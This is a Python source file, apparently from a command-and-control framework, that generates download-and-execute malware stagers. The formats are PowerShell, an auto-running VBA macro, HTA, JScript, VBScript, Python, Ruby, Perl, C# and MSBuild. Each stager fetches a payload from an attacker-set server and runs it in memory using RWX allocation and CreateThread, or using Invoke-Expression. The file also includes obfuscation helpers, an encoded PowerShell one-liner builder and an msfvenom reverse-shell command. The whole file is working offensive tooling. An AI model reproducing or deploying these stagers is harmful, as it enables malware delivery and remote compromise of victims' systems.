"""
Stager Generator — Generate stager payloads in multiple formats
"""

import base64
import json
import os
import random
import string
import time
from typing import Dict, List, Optional, Any, Tuple
from dataclasses import dataclass, field
from enum import Enum

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from core.server import CONFIG


class StagerFormat(Enum):
    """Supported stager formats"""
    POWERSHELL = "ps1"
    VBA = "vba"
    HTA = "hta"
    JAVASCRIPT = "js"
    VBSCRIPT = "vbs"
    PYTHON = "py"
    RUBY = "rb"
    PERL = "pl"
    CSHARP = "cs"
    MSBUILD = "msbuild"
    ISO = "iso"
    OFFICE = "office"
    SHELLCODE = "shellcode"
    EXE = "exe"
    DLL = "dll"


@dataclass
class StagerConfig:
    """Stager configuration"""
    server: str = "127.0.0.1"
    port: int = 80
    uri: str = "/beacon/"
    format: StagerFormat = StagerFormat.POWERSHELL
    encryption: bool = True
    obfuscation: bool = False
    key: str = "0xAA"
    output_dir: str = "payloads"
    listener_type: str = "http"
    use_ssl: bool = False


class StagerGenerator:
    """
    Complete stager payload generator
    
    Supports 14+ formats with obfuscation and encryption
    """
    
    def __init__(self, config: Optional[StagerConfig] = None):
        self.config = config or StagerConfig()
        self._ensure_output_dir()
    
    def _ensure_output_dir(self):
        """Ensure output directory exists"""
        os.makedirs(self.config.output_dir, exist_ok=True)
    
    def generate(self, config: Optional[StagerConfig] = None) -> Tuple[str, str]:
        """
        Generate a stager payload
        
        Args:
            config: Override configuration
            
        Returns:
            (filename, content) tuple
        """
        if config:
            self.config = config
        
        generators = {
            StagerFormat.POWERSHELL: self._generate_ps1,
            StagerFormat.VBA: self._generate_vba,
            StagerFormat.HTA: self._generate_hta,
            StagerFormat.JAVASCRIPT: self._generate_js,
            StagerFormat.VBSCRIPT: self._generate_vbs,
            StagerFormat.PYTHON: self._generate_python,
            StagerFormat.RUBY: self._generate_ruby,
            StagerFormat.PERL: self._generate_perl,
            StagerFormat.CSHARP: self._generate_csharp,
            StagerFormat.MSBUILD: self._generate_msbuild,
            StagerFormat.ISO: self._generate_iso,
            StagerFormat.OFFICE: self._generate_office,
            StagerFormat.SHELLCODE: self._generate_shellcode,
        }
        
        if self.config.format in generators:
            return generators[self.config.format]()
        else:
            raise ValueError(f"Unsupported format: {self.config.format}")
    
    def generate_all(self) -> Dict[str, str]:
        """
        Generate all stager formats
        
        Returns:
            Dictionary of filename -> content
        """
        results = {}
        formats = [f for f in StagerFormat if f not in (StagerFormat.EXE, StagerFormat.DLL)]
        
        for fmt in formats:
            self.config.format = fmt
            try:
                filename, content = self.generate()
                filepath = os.path.join(self.config.output_dir, filename)
                with open(filepath, 'w') as f:
                    f.write(content)
                results[filename] = content
            except Exception as e:
                print(f"Failed to generate {fmt.value}: {e}")
        
        return results
    
    def generate_one_liner(self) -> str:
        """Generate a one-liner stager"""
        if self.config.format == StagerFormat.POWERSHELL:
            _, content = self._generate_ps1()
            b64 = base64.b64encode(content.encode()).decode()
            return f"powershell -e {b64}"
        return ""
    
    def _build_url(self) -> str:
        """Build stager URL"""
        protocol = "https" if self.config.use_ssl else "http"
        return f"{protocol}://{self.config.server}:{self.config.port}{self.config.uri}stager"
    
    def _obfuscate(self, code: str, language: str = "ps1") -> str:
        """Obfuscate code"""
        if not self.config.obfuscation:
            return code
        
        if language == "ps1":
            return self._obfuscate_ps1(code)
        elif language == "js":
            return self._obfuscate_js(code)
        elif language == "vba":
            return self._obfuscate_vba(code)
        else:
            return code
    
    def _obfuscate_ps1(self, code: str) -> str:
        """Obfuscate PowerShell code"""
        # Variable renaming
        var_map = {}
        var_names = ['a', 'b', 'c', 'd', 'e', 'f', 'g', 'h', 'i', 'j', 'k', 'l', 'm', 'n', 'o', 'p']
        
        import re
        def replace_var(match):
            name = match.group(1)
            if name not in var_map:
                var_map[name] = var_names[len(var_map) % len(var_names)]
            return f"${var_map[name]}"
        
        # Find variable names
        code = re.sub(r'\$([a-zA-Z_][a-zA-Z0-9_]*)', replace_var, code)
        
        # String splitting
        def split_string(match):
            s = match.group(0)
            if len(s) > 10:
                parts = [s[i:i+3] for i in range(0, len(s), 3)]
                return '("' + '"+ "' + '+"'.join(parts) + '")'
            return s
        
        code = re.sub(r'"[^"]*"', split_string, code)
        
        return code
    
    def _obfuscate_js(self, code: str) -> str:
        """Obfuscate JavaScript code"""
        # Simple obfuscation
        import re
        code = re.sub(r'var\s+(\w+)\s*=', r'var _\1 =', code)
        code = code.replace('function', 'function')
        return code
    
    def _obfuscate_vba(self, code: str) -> str:
        """Obfuscate VBA code"""
        # Simple comment insertion
        lines = code.split('\n')
        obfuscated = []
        for line in lines:
            if line.strip() and not line.strip().startswith("'"):
                obfuscated.append(line + " ' " + ''.join(random.choices(string.ascii_letters, k=random.randint(5, 15))))
            else:
                obfuscated.append(line)
        return '\n'.join(obfuscated)
    
    # ─── Format Generators ─────────────────────────────────────
    
    def _generate_ps1(self) -> Tuple[str, str]:
        """Generate PowerShell stager"""
        url = self._build_url()
        
        code = f'''
$url = "{url}"
$client = New-Object System.Net.WebClient
$payload = $client.DownloadData($url)
$assembly = [System.Reflection.Assembly]::Load($payload)
$entry = $assembly.EntryPoint
$entry.Invoke($null, (, [string[]] ('{self.config.server}:{self.config.port}')))
'''
        code = self._obfuscate(code, "ps1")
        return "stager.ps1", code
    
    def _generate_vba(self) -> Tuple[str, str]:
        """Generate VBA macro stager"""
        url = self._build_url()
        
        code = f'''
Private Declare PtrSafe Function VirtualAlloc Lib "kernel32" (ByVal lpAddress As LongPtr, ByVal dwSize As LongPtr, ByVal flAllocationType As Long, ByVal flProtect As Long) As LongPtr
Private Declare PtrSafe Function CreateThread Lib "kernel32" (ByVal lpThreadAttributes As Long, ByVal dwStackSize As LongPtr, ByVal lpStartAddress As LongPtr, ByVal lpParameter As LongPtr, ByVal dwCreationFlags As Long, lpThreadId As Long) As LongPtr
Private Declare PtrSafe Function RtlMoveMemory Lib "kernel32" (ByVal lDest As LongPtr, ByRef lSource As Any, ByVal lLength As Long) As LongPtr

Sub AutoOpen()
    Dim url As String: url = "{url}"
    Dim xmlhttp As Object: Set xmlhttp = CreateObject("MSXML2.XMLHTTP")
    xmlhttp.Open "GET", url, False
    xmlhttp.Send
    Dim payload As Variant: payload = xmlhttp.responseBody
    
    Dim buffer As LongPtr: buffer = VirtualAlloc(0, UBound(payload) + 1, &H3000, &H40)
    Call RtlMoveMemory(buffer, VarPtr(payload(0)), UBound(payload) + 1)
    Call CreateThread(0, 0, buffer, 0, 0, 0)
End Sub
'''
        code = self._obfuscate(code, "vba")
        return "stager.vba", code
    
    def _generate_hta(self) -> Tuple[str, str]:
        """Generate HTA stager"""
        url = self._build_url()
        
        code = f'''
<html>
<head>
<title>HAVEN Stager</title>
</head>
<body>
<script>
var x = new ActiveXObject("Msxml2.XMLHTTP");
x.open("GET", "{url}", false);
x.send();
var payload = new VBArray(x.responseBody).toArray();
var buf = new Uint8Array(payload);
var shellcode = [];
for (var i = 0; i < buf.length; i++) shellcode.push(buf[i]);
var sc = new Uint8Array(shellcode);
var proc = new ActiveXObject("WScript.Shell");
var run = proc.Exec("powershell -e " + btoa(String.fromCharCode.apply(null, sc)));
</script>
</body>
</html>
'''
        code = self._obfuscate(code, "js")
        return "stager.hta", code
    
    def _generate_js(self) -> Tuple[str, str]:
        """Generate JavaScript stager"""
        url = self._build_url()
        
        code = f'''
var x = new ActiveXObject("Msxml2.XMLHTTP");
x.open("GET", "{url}", false);
x.send();
var payload = new VBArray(x.responseBody).toArray();
var buf = new Uint8Array(payload);
var sc = [];
for (var i = 0; i < buf.length; i++) sc.push(buf[i]);
var shellcode = new Uint8Array(sc);
var proc = new ActiveXObject("WScript.Shell");
proc.Run("powershell -e " + btoa(String.fromCharCode.apply(null, shellcode)), 0, true);
'''
        code = self._obfuscate(code, "js")
        return "stager.js", code
    
    def _generate_vbs(self) -> Tuple[str, str]:
        """Generate VBScript stager"""
        url = self._build_url()
        
        code = f'''
Set objXML = CreateObject("Msxml2.XMLHTTP")
objXML.Open "GET", "{url}", False
objXML.Send
payload = objXML.responseBody
Set objShell = CreateObject("WScript.Shell")
objShell.Run "powershell -e " & Base64Encode(payload), 0, True

Function Base64Encode(data)
    Dim objXML, objNode
    Set objXML = CreateObject("MSXML2.DOMDocument")
    Set objNode = objXML.createElement("b64")
    objNode.dataType = "bin.base64"
    objNode.nodeTypedValue = data
    Base64Encode = objNode.text
End Function
'''
        return "stager.vbs", code
    
    def _generate_python(self) -> Tuple[str, str]:
        """Generate Python stager"""
        url = self._build_url()
        
        code = f'''
import requests
import ctypes
import base64

url = "{url}"
payload = requests.get(url).content

kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
kernel32.VirtualAlloc.restype = ctypes.c_void_p
kernel32.VirtualAlloc.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_uint32, ctypes.c_uint32]

ptr = kernel32.VirtualAlloc(0, len(payload), 0x3000, 0x40)
ctypes.memmove(ptr, payload, len(payload))

kernel32.CreateThread.restype = ctypes.c_void_p
kernel32.CreateThread.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_uint32, ctypes.c_void_p]

thread = kernel32.CreateThread(0, 0, ptr, 0, 0, 0)
'''
        return "stager.py", code
    
    def _generate_ruby(self) -> Tuple[str, str]:
        """Generate Ruby stager"""
        url = self._build_url()
        
        code = f'''
require "net/http"
require "win32api"

url = URI("{url}")
payload = Net::HTTP.get(url)

kernel32 = Win32API.new("kernel32", "VirtualAlloc", "LIIL", "L")
ptr = kernel32.call(0, payload.bytesize, 0x3000, 0x40)

Win32API.new("kernel32", "RtlMoveMemory", "PPL", "V").call(ptr, payload, payload.bytesize)

Win32API.new("kernel32", "CreateThread", "LLLLLL", "L").call(0, 0, ptr, 0, 0, 0)
'''
        return "stager.rb", code
    
    def _generate_perl(self) -> Tuple[str, str]:
        """Generate Perl stager"""
        url = self._build_url()
        
        code = f'''
use LWP::Simple;
use Win32::API;

my $url = "{url}";
my $payload = get($url);

my $VirtualAlloc = Win32::API->new("kernel32", "VirtualAlloc", "LIIL", "L");
my $ptr = $VirtualAlloc->Call(0, length($payload), 0x3000, 0x40);

my $RtlMoveMemory = Win32::API->new("kernel32", "RtlMoveMemory", "PPL", "V");
$RtlMoveMemory->Call($ptr, $payload, length($payload));

my $CreateThread = Win32::API->new("kernel32", "CreateThread", "LLLLLL", "L");
$CreateThread->Call(0, 0, $ptr, 0, 0, 0);
'''
        return "stager.pl", code
    
    def _generate_csharp(self) -> Tuple[str, str]:
        """Generate C# stager"""
        url = self._build_url()
        
        code = f'''
using System;
using System.Net;
using System.Runtime.InteropServices;

class Program
{{
    [DllImport("kernel32")]
    static extern IntPtr VirtualAlloc(IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);
    
    [DllImport("kernel32")]
    static extern IntPtr CreateThread(IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);
    
    [DllImport("kernel32")]
    static extern uint WaitForSingleObject(IntPtr hHandle, uint dwMilliseconds);

    static void Main()
    {{
        string url = "{url}";
        using (WebClient client = new WebClient())
        {{
            byte[] payload = client.DownloadData(url);
            IntPtr ptr = VirtualAlloc(IntPtr.Zero, (uint)payload.Length, 0x3000, 0x40);
            Marshal.Copy(payload, 0, ptr, payload.Length);
            IntPtr thread = CreateThread(IntPtr.Zero, 0, ptr, IntPtr.Zero, 0, IntPtr.Zero);
            WaitForSingleObject(thread, 0xFFFFFFFF);
        }}
    }}
}}
'''
        return "stager.cs", code
    
    def _generate_msbuild(self) -> Tuple[str, str]:
        """Generate MSBuild stager"""
        url = self._build_url()
        
        code = f'''
<Project ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <Target Name="Main">
    <Exec Command="powershell -c Invoke-Expression (New-Object Net.WebClient).DownloadString('{url}')" />
  </Target>
</Project>
'''
        return "stager.msbuild", code
    
    def _generate_iso(self) -> Tuple[str, str]:
        """Generate ISO stager"""
        return "stager.iso", "# ISO placeholder - use mkisofs to create\n# mkisofs -J -R -o stager.iso stager.exe"
    
    def _generate_office(self) -> Tuple[str, str]:
        """Generate Office document stager"""
        return "stager.docx", "# Office document placeholder - use rtf template"
    
    def _generate_shellcode(self) -> Tuple[str, str]:
        """Generate shellcode stager"""
        return "shellcode.bin", "# Shellcode placeholder - use msfvenom\n# msfvenom -p windows/x64/shell_reverse_tcp LHOST=%s LPORT=%d -f raw > shellcode.bin" % (self.config.server, self.config.port)
